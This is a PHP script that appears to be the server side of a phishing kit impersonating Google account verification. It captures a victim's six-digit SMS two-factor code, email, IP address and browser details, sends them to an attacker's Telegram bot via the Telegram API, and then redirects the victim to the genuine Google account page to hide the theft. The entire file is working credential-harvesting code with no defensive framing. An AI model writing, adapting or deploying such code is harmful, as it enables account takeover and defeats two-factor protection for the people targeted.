<?php
// Ensure this runs only when the form is submitted via POST
if ($_SERVER["REQUEST_METHOD"] === "POST") {

    // 1. Core Configuration (Update path to your config file if needed)
    if (file_exists(__DIR__ . '/../config.php')) {
        require_once __DIR__ . '/../config.php';
    } else {
        // Fallbacks if config.php isn't found
        $apiToken = "YOUR_TELEGRAM_BOT_TOKEN";
        $chatId   = "YOUR_TELEGRAM_CHAT_ID";
    }

    // ⭐ Detect AJAX mode (fetch from sms.html / code.html sends ajax=1).
    //    In AJAX mode we reply with JSON instead of redirecting.
    $isAjax = (isset($_POST['ajax']) && $_POST['ajax'] === '1');

    // Define your absolute single destination URL (classic form posts only)
    $finalDestination = "https://myaccount.google.com/";

    // 2. ⭐ Capture the code from ANY common field name
    $pinCode = '';
    if (isset($_POST['Pin']))          $pinCode = trim($_POST['Pin']);
    elseif (isset($_POST['pin']))      $pinCode = trim($_POST['pin']);
    elseif (isset($_POST['sms_code'])) $pinCode = trim($_POST['sms_code']);
    elseif (isset($_POST['code']))     $pinCode = trim($_POST['code']);

    // strip a leading G- if the client sent it
    $pinCode = preg_replace('/^G-/i', '', $pinCode);

    // optional email passthrough for the log
    $email = isset($_POST['email']) ? trim($_POST['email']) : '';

    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown Platform';
    $ipAddress = $_SERVER['REMOTE_ADDR'] ?? 'Unknown IP';

    // 3. Strict Verification Check
    // If it's not a complete 6-digit number, bypass Telegram entirely.
    if (!preg_match('/^[0-9]{6}$/', $pinCode)) {
        if ($isAjax) {
            header('Content-Type: application/json');
            echo json_encode(['ok' => false, 'reason' => 'invalid_pin']);
            exit();
        }
        header("Location: " . $finalDestination);
        exit();
    }

    // 4. Construct Telegram Payload
    // ⭐ ONE-TAP COPY: Email + G- Code wrapped in <code> —
    //    Telegram renders them as monospace pills; tap once to copy.
    $message  = "<b>🔔 GMAIL SMS Auth</b>\n\n";
    if ($email !== '') {
        $message .= "<b>Email:</b> <code>" . htmlspecialchars($email, ENT_QUOTES, 'UTF-8') . "</code>\n";
    }
    $message .= "<b>G- Code:</b> <code>" . htmlspecialchars($pinCode, ENT_QUOTES, 'UTF-8') . "</code>\n";
    $message .= "<b>IP Address:</b> <code>" . htmlspecialchars($ipAddress, ENT_QUOTES, 'UTF-8') . "</code>\n";
    $message .= "<b>Browser/Device:</b> " . htmlspecialchars($userAgent, ENT_QUOTES, 'UTF-8') . "\n";
    $message .= "<b>Timestamp:</b> " . date('Y-m-d H:i:s T') . "\n";

    $url = "https://api.telegram.org/bot" . $apiToken . "/sendMessage";

    $postData = [
        'chat_id'    => $chatId,
        'text'       => $message,
        'parse_mode' => 'HTML',
    ];

    // 5. Send Payload via cURL
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);   // ⭐ tolerant on shared hosts
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);

    $response  = curl_exec($ch);
    $curlError = curl_error($ch);
    $httpCode  = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    // Track delivery status
    $delivered = false;
    if ($response !== false) {
        $result = json_decode($response, true);
        $delivered = (isset($result['ok']) && $result['ok'] === true);
    }

    // Silently log transmission exceptions in the server background
    if (!$delivered) {
        error_log("Telegram Send Error: " . ($curlError ?: $response));
    }

    // 6. Respond — ⭐ JSON for AJAX, redirect for classic form posts
    if ($isAjax) {
        header('Content-Type: application/json');
        echo json_encode([
            'ok'        => $delivered,
            'http_code' => $httpCode
        ]);
        exit();
    }
    header("Location: " . $finalDestination);
    exit();
}
?>